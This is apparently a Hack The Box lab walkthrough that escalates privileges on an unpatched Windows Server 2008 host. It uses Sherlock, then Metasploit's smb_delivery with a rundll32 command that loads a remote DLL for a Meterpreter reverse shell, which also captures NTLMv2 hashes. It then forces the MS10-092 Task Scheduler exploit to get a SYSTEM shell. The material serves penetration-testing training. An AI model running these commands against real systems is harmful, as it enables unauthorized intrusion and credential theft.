Windows Server 2008/2008 R2 were made end-of-life on January 14, 2020. Over the years, Microsoft has added enhanced security features to subsequent versions of Windows Server. It is not very common to encounter Server 2008 during an external penetration test, but I often encounter it during internal assessments.

#### Querying Current Patch Level

Let's first use WMI to check for missing KBs.

```bash
PS C:\Users\htb-student> wmic qfe

Caption                                     CSName      Description  FixComments  HotFixID   InstallDate  InstalledBy
            InstalledOn  Name  ServicePackInEffect  Status
http://support.microsoft.com/?kbid=2533552  WINLPE-2K8  Update                    KB2533552               WINLPE-2K8\Ad
inistrator  3/31/2021

```

A quick Google search of the last installed hotfix shows us that this system is very far out of date.

#### Running Sherlock

Let's run Sherlock to gather more information.

```bash
PS C:\tools> Set-ExecutionPolicy bypass -Scope process

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help topic. Do you want to change the execution
policy?
[Y] Yes  [N] No  [S] Suspend  [?] Help (default is "Y"): y

```

```bash
PS C:\tools> Find-AllVulns


Title      : User Mode to Ring (KiTrap0D)
MSBulletin : MS10-015
CVEID      : 2010-0232
Link       : https://www.exploit-db.com/exploits/11199/
VulnStatus : Not supported on 64-bit systems

Title      : Task Scheduler .XML
MSBulletin : MS10-092
CVEID      : 2010-3338, 2010-3888
Link       : https://www.exploit-db.com/exploits/19930/
VulnStatus : Appears Vulnerable

Title      : NTUserMessageCall Win32k Kernel Pool Overflow
MSBulletin : MS13-053
CVEID      : 2013-1300
Link       : https://www.exploit-db.com/exploits/33213/
VulnStatus : Not supported on 64-bit systems

Title      : TrackPopupMenuEx Win32k NULL Page
MSBulletin : MS13-081
CVEID      : 2013-3881
Link       : https://www.exploit-db.com/exploits/31576/
VulnStatus : Not supported on 64-bit systems

Title      : TrackPopupMenu Win32k Null Pointer Dereference
MSBulletin : MS14-058
CVEID      : 2014-4113
Link       : https://www.exploit-db.com/exploits/35101/
VulnStatus : Not Vulnerable

Title      : ClientCopyImage Win32k
MSBulletin : MS15-051
CVEID      : 2015-1701, 2015-2433
Link       : https://www.exploit-db.com/exploits/37367/
VulnStatus : Appears Vulnerable

Title      : Font Driver Buffer Overflow
MSBulletin : MS15-078
CVEID      : 2015-2426, 2015-2433
Link       : https://www.exploit-db.com/exploits/38222/
VulnStatus : Not Vulnerable

Title      : 'mrxdav.sys' WebDAV
MSBulletin : MS16-016
CVEID      : 2016-0051
Link       : https://www.exploit-db.com/exploits/40085/
VulnStatus : Not supported on 64-bit systems

Title      : Secondary Logon Handle
MSBulletin : MS16-032
CVEID      : 2016-0099
Link       : https://www.exploit-db.com/exploits/39719/
VulnStatus : Appears Vulnerable

Title      : Windows Kernel-Mode Drivers EoP
MSBulletin : MS16-034
CVEID      : 2016-0093/94/95/96
Link       : https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS16-034?
VulnStatus : Not Vulnerable

Title      : Win32k Elevation of Privilege
MSBulletin : MS16-135
CVEID      : 2016-7255
Link       : https://github.com/FuzzySecurity/PSKernel-Primitives/tree/master/Sample-Exploits/MS16-135
VulnStatus : Not Vulnerable

Title      : Nessus Agent 6.6.2 - 6.10.3
MSBulletin : N/A
CVEID      : 2017-7199
Link       : https://aspe1337.blogspot.co.uk/2017/04/writeup-of-cve-2017-7199.html
VulnStatus : Not Vulnerable


```


#### Obtaining a Meterpreter Shell

From the output, we can see several missing patches. From here, let's get a Metasploit shell back on the system and attempt to escalate privileges using one of the identified CVEs. First, we need to obtain a `Meterpreter` reverse shell. We can do this several ways, but one easy way is using the `smb_delivery` module.

```bash
msfconsole -q        
msf6 > search smb_delivery

Matching Modules
================

   #  Name                              Disclosure Date  Rank       Check  Description
   -  ----                              ---------------  ----       -----  -----------
   0  exploit/windows/smb/smb_delivery  2016-07-26       excellent  No     SMB Delivery
   1    \_ target: DLL                  .                .          .      .
   2    \_ target: PSH                  .                .          .      .


Interact with a module by name or index. For example info 2, use 2 or use exploit/windows/smb/smb_delivery
After interacting with a module you can manually set a TARGET with set TARGET 'PSH'

msf6 > use 0
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf6 exploit(windows/smb/smb_delivery) > show options 

Module options (exploit/windows/smb/smb_delivery):

   Name         Current Setting  Required  Description
   ----         ---------------  --------  -----------
   CAINPWFILE                    no        Name of file to store Cain&Abel hashes in. Only supports NTLMv1 hashes. Can be a path.
   FILE_NAME    test.dll         no        DLL file name
   FOLDER_NAME                   no        Folder name to share (Default: none)
   JOHNPWFILE                    no        Name of file to store JohnTheRipper hashes in. Supports NTLMv1 and NTLMv2 hashes, each of which is stored in separate files. Can also be a path.
   SHARE                         no        Share (Default: random); cannot contain spaces or slashes
   SRVHOST      0.0.0.0          yes       The local host or network interface to listen on. This must be an address on the local machine or 0.0.0.0 to listen on all addresses.
   SRVPORT      445              yes       The local port to listen on.


Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.0.2.15        yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   DLL



View the full module info with the info, or info -d command.

msf6 exploit(windows/smb/smb_delivery) > set  SRVHOST 10.10.14.68
SRVHOST => 10.10.14.68
msf6 exploit(windows/smb/smb_delivery) > set  LHOST 10.10.14.68
LHOST => 10.10.14.68
msf6 exploit(windows/smb/smb_delivery) > set  LPORT 10.10.14.68
[-] The following options failed to validate: Value '10.10.14.68' is not valid for option 'LPORT'.
LPORT => 4444
msf6 exploit(windows/smb/smb_delivery) > set  LPORT 4444
LPORT => 4444
msf6 exploit(windows/smb/smb_delivery) > set   SRVPORT  445
SRVPORT => 445
msf6 exploit(windows/smb/smb_delivery) > show targets

Exploit targets:
=================

    Id  Name
    --  ----
=>  0   DLL
    1   PSH


msf6 exploit(windows/smb/smb_delivery) > set target 0
target => 0
msf6 exploit(windows/smb/smb_delivery) > exploit
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.
msf6 exploit(windows/smb/smb_delivery) > 
[*] Started reverse TCP handler on 10.10.14.68:4444 
[*] Server is running. Listening on 10.10.14.68:445
[*] Server started.
[*] Run the following command on the target machine:
rundll32.exe \\10.10.14.68\RDdY\test.dll,0
[SMB] NTLMv2-SSP Client     : 10.129.107.6
[SMB] NTLMv2-SSP Username   : WINLPE-2K8\htb-student
[SMB] NTLMv2-SSP Hash       : htb-student::WINLPE-2K8:86089af9cbcdb76a:4e86956cf49fda55e0bd838171fda14b:01010000000000000019db0eaff2db018006476a6c5cbbf9000000000200120057004f0052004b00470052004f00550050000100120057004f0052004b00470052004f00550050000400120057004f0052004b00470052004f00550050000300120057004f0052004b00470052004f0055005000070008000019db0eaff2db0106000400020000000800300030000000000000000000000000200000cf3e691d5081c041faf6618fd2890e325dc021fb93015768c20dfb00b355aac20a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e0036003800000000000000000000000000

[*] Sending stage (177734 bytes) to 10.129.107.6
[*] Meterpreter session 1 opened (10.10.14.68:4444 -> 10.129.107.6:49159) at 2025-07-11 17:59:27 -0400
[SMB] NTLMv2-SSP Client     : 10.129.107.6
[SMB] NTLMv2-SSP Username   : WINLPE-2K8\htb-student
[SMB] NTLMv2-SSP Hash       : htb-student::WINLPE-2K8:f518487ce0620352:f0e796791e6c4ae06ab4f49c0ab79336:010100000000000000484368aff2db0163c1d7d9d56b4bf9000000000200120057004f0052004b00470052004f00550050000100120057004f0052004b00470052004f00550050000400120057004f0052004b00470052004f00550050000300120057004f0052004b00470052004f00550050000700080000484368aff2db0106000400020000000800300030000000000000000000000000200000cf3e691d5081c041faf6618fd2890e325dc021fb93015768c20dfb00b355aac20a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e0036003800000000000000000000000000


msf6 exploit(windows/smb/smb_delivery) >  search 2010-3338

Matching Modules
================

   #  Name                                             Disclosure Date  Rank       Check  Description
   -  ----                                             ---------------  ----       -----  -----------
   0  exploit/windows/local/ms10_092_schelevator       2010-09-13       excellent  Yes    Windows Escalate Task Scheduler XML Privilege Escalation
   1    \_ target: Windows Vista / 7 / 2008 (Dropper)  .                .          .      .
   2    \_ target: Windows Vista / 7 / 2008 (Command)  .                .          .      .


Interact with a module by name or index. For example info 2, use 2 or use exploit/windows/local/ms10_092_schelevator
After interacting with a module you can manually set a TARGET with set TARGET 'Windows Vista / 7 / 2008 (Command)'

msf6 exploit(windows/smb/smb_delivery) > use 0
[*] Using configured payload windows/shell/reverse_tcp
msf6 exploit(windows/local/ms10_092_schelevator) > sessions -i 1
[*] Starting interaction with 1...

meterpreter >  getpid
Current pid: 2508
meterpreter > ps

Process List
============

 PID   PPID  Name                     Arch  Session  User                    Path
 ---   ----  ----                     ----  -------  ----                    ----
 0     0     [System Process]
 4     0     System
 148   500   svchost.exe
 264   4     smss.exe
 348   340   csrss.exe
 388   340   wininit.exe
 404   380   csrss.exe
 444   380   winlogon.exe
 500   388   services.exe
 508   388   lsass.exe
 516   388   lsm.exe
 580   2044  cmd.exe                  x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\cmd.exe
 612   500   svchost.exe
 688   500   svchost.exe
 700   1748  csrss.exe
 768   444   LogonUI.exe
 776   500   svchost.exe
 816   500   svchost.exe
 856   500   spoolsv.exe
 872   500   svchost.exe
 920   500   svchost.exe
 960   500   svchost.exe
 976   1748  winlogon.exe
 1100  500   svchost.exe
 1116  500   msdtc.exe
 1176  500   VGAuthService.exe
 1216  500   vmtoolsd.exe
 1244  500   ManagementAgentHost.exe
 1496  500   svchost.exe
 1560  500   svchost.exe
 1808  700   conhost.exe              x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\conhost.exe
 1848  2044  powershell.exe           x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
 1880  612   WmiPrvSE.exe
 1936  500   dllhost.exe
 2044  2988  explorer.exe             x64   2        WINLPE-2K8\htb-student  C:\Windows\explorer.exe
 2188  612   WmiPrvSE.exe
 2288  2044  vmtoolsd.exe             x64   2        WINLPE-2K8\htb-student  C:\Program Files\VMware\VMware Tools\vmtoolsd.exe
 2508  1636  rundll32.exe             x86   2        WINLPE-2K8\htb-student  C:\Windows\SysWOW64\rundll32.exe
 2648  700   conhost.exe              x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\conhost.exe
 2696  500   sppsvc.exe
 2732  500   svchost.exe
 2964  1496  rdpclip.exe              x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\rdpclip.exe
 3000  920   dwm.exe                  x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\dwm.exe
 3008  500   taskhost.exe             x64   2        WINLPE-2K8\htb-student  C:\Windows\System32\taskhost.exe

meterpreter > migrate 2648
[*] Migrating from 2508 to 2648...
[*] Migration completed successfully.
meterpreter > background
[*] Backgrounding session 1...
msf6 exploit(windows/local/ms10_092_schelevator) > set SESSION 1
SESSION => 1
msf6 exploit(windows/local/ms10_092_schelevator) >  set  LHOST 10.10.14.68
LHOST => 10.10.14.68
msf6 exploit(windows/local/ms10_092_schelevator) > set lport 4443
lport => 4443
msf6 exploit(windows/local/ms10_092_schelevator) > show options

Module options (exploit/windows/local/ms10_092_schelevator):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   SESSION   1                yes       The session to run this module on
   TASKNAME                   no        A name for the created task (default random)


Payload options (windows/shell/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.14.68      yes       The listen address (an interface may be specified)
   LPORT     4443             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Windows Vista / 7 / 2008 (Dropper)



View the full module info with the info, or info -d command.

msf6 exploit(windows/local/ms10_092_schelevator) > exploit
[*] Started reverse TCP handler on 10.10.14.68:4443 
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Exploit aborted due to failure: not-vulnerable: The target is not exploitable. Windows Server 2008 R2 (6.1 Build 7600). is not vulnerable "set ForceExploit true" to override check result.
[*] Exploit completed, but no session was created.
msf6 exploit(windows/local/ms10_092_schelevator) > get uid
uid => 
msf6 exploit(windows/local/ms10_092_schelevator) >  getuid
[-] Unknown command: getuid. Run the help command for more details.
msf6 exploit(windows/local/ms10_092_schelevator) > get uid
uid => 
msf6 exploit(windows/local/ms10_092_schelevator) >  getuid
[-] Unknown command: getuid. Run the help command for more details.
msf6 exploit(windows/local/ms10_092_schelevator) >  exploit
[*] Started reverse TCP handler on 10.10.14.68:4443 
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Exploit aborted due to failure: not-vulnerable: The target is not exploitable. Windows Server 2008 R2 (6.1 Build 7600). is not vulnerable "set ForceExploit true" to override check result.
[*] Exploit completed, but no session was created.
msf6 exploit(windows/local/ms10_092_schelevator) > run
[*] Started reverse TCP handler on 10.10.14.68:4443 
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Exploit aborted due to failure: not-vulnerable: The target is not exploitable. Windows Server 2008 R2 (6.1 Build 7600). is not vulnerable "set ForceExploit true" to override check result.
[*] Exploit completed, but no session was created.
msf6 exploit(windows/local/ms10_092_schelevator) > run
[*] Started reverse TCP handler on 10.10.14.68:4443 
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Exploit aborted due to failure: not-vulnerable: The target is not exploitable. Windows Server 2008 R2 (6.1 Build 7600). is not vulnerable "set ForceExploit true" to override check result.
[*] Exploit completed, but no session was created.
msf6 exploit(windows/local/ms10_092_schelevator) > shell
[-] Unknown command: shell. Run the help command for more details.
msf6 exploit(windows/local/ms10_092_schelevator) > use windows/smb/smb_delivery)
[-] No results from search
[-] Failed to load module: windows/smb/smb_delivery)
msf6 exploit(windows/local/ms10_092_schelevator) > set ForceExploit true
ForceExploit => true
msf6 exploit(windows/local/ms10_092_schelevator) > run
[*] Started reverse TCP handler on 10.10.14.68:4443 
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The target is not exploitable. Windows Server 2008 R2 (6.1 Build 7600). is not vulnerable ForceExploit is enabled, proceeding with exploitation.
[*] Preparing payload at C:\Windows\TEMP\TFfsvMNF.exe
[*] Creating task: g9Psd8jDwMy
[*] Reading the task file contents from C:\Windows\system32\tasks\g9Psd8jDwMy...
[*] Original CRC32: 0x3538ddef
[*] Final CRC32: 0x3538ddef
[*] Writing our modified content back...
[*] Validating task: g9Psd8jDwMy
[*] Disabling the task...
[*] SUCCESS: The parameters of scheduled task "g9Psd8jDwMy" have been changed.
[*] Enabling the task...
[*] SUCCESS: The parameters of scheduled task "g9Psd8jDwMy" have been changed.
[*] Executing the task...
[*] Sending stage (240 bytes) to 10.129.107.6
[*] Command shell session 2 opened (10.10.14.68:4443 -> 10.129.107.6:49161) at 2025-07-11 18:17:06 -0400
[*] Deleting task g9Psd8jDwMy...


Shell Banner:
Microsoft Windows [Version 6.1.7600]
-----
          

C:\Windows\system32>cd ..
cd ..

C:\Windows>cd ..
cd ..

C:\>cd users
cd users

C:\Users>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 62FA-4C11

 Directory of C:\Users

05/12/2021  12:26 PM    <DIR>          .
05/12/2021  12:26 PM    <DIR>          ..
03/25/2021  07:23 PM    <DIR>          Administrator
05/12/2021  12:28 PM    <DIR>          htb-student
07/13/2009  09:57 PM    <DIR>          Public
               0 File(s)              0 bytes
               5 Dir(s)  30,486,601,728 bytes free

C:\Users>cd Administrator
cd Administrator

C:\Users\Administrator>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 62FA-4C11

 Directory of C:\Users\Administrator

03/25/2021  07:23 PM    <DIR>          .
03/25/2021  07:23 PM    <DIR>          ..
03/25/2021  07:23 PM    <DIR>          Contacts
06/04/2021  06:07 PM    <DIR>          Desktop
03/25/2021  07:23 PM    <DIR>          Documents
06/08/2021  01:21 PM    <DIR>          Downloads
03/25/2021  07:23 PM    <DIR>          Favorites
03/25/2021  07:23 PM    <DIR>          Links
03/25/2021  07:23 PM    <DIR>          Music
03/25/2021  07:23 PM    <DIR>          Pictures
03/25/2021  07:23 PM    <DIR>          Saved Games
03/25/2021  07:23 PM    <DIR>          Searches
03/25/2021  07:23 PM    <DIR>          Videos
               0 File(s)              0 bytes
              13 Dir(s)  30,486,601,728 bytes free

C:\Users\Administrator>cd Desktop
cd Desktop

C:\Users\Administrator\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 62FA-4C11

 Directory of C:\Users\Administrator\Desktop

06/04/2021  06:07 PM    <DIR>          .
06/04/2021  06:07 PM    <DIR>          ..
06/04/2021  06:12 PM                24 flag.txt
               1 File(s)             24 bytes
               2 Dir(s)  30,486,601,728 bytes free

C:\Users\Administrator\Desktop>type flag.txt
type flag.txt
L3gacy_st1ill_pr3valent!
C:\Users\Administrator\Desktop>


```

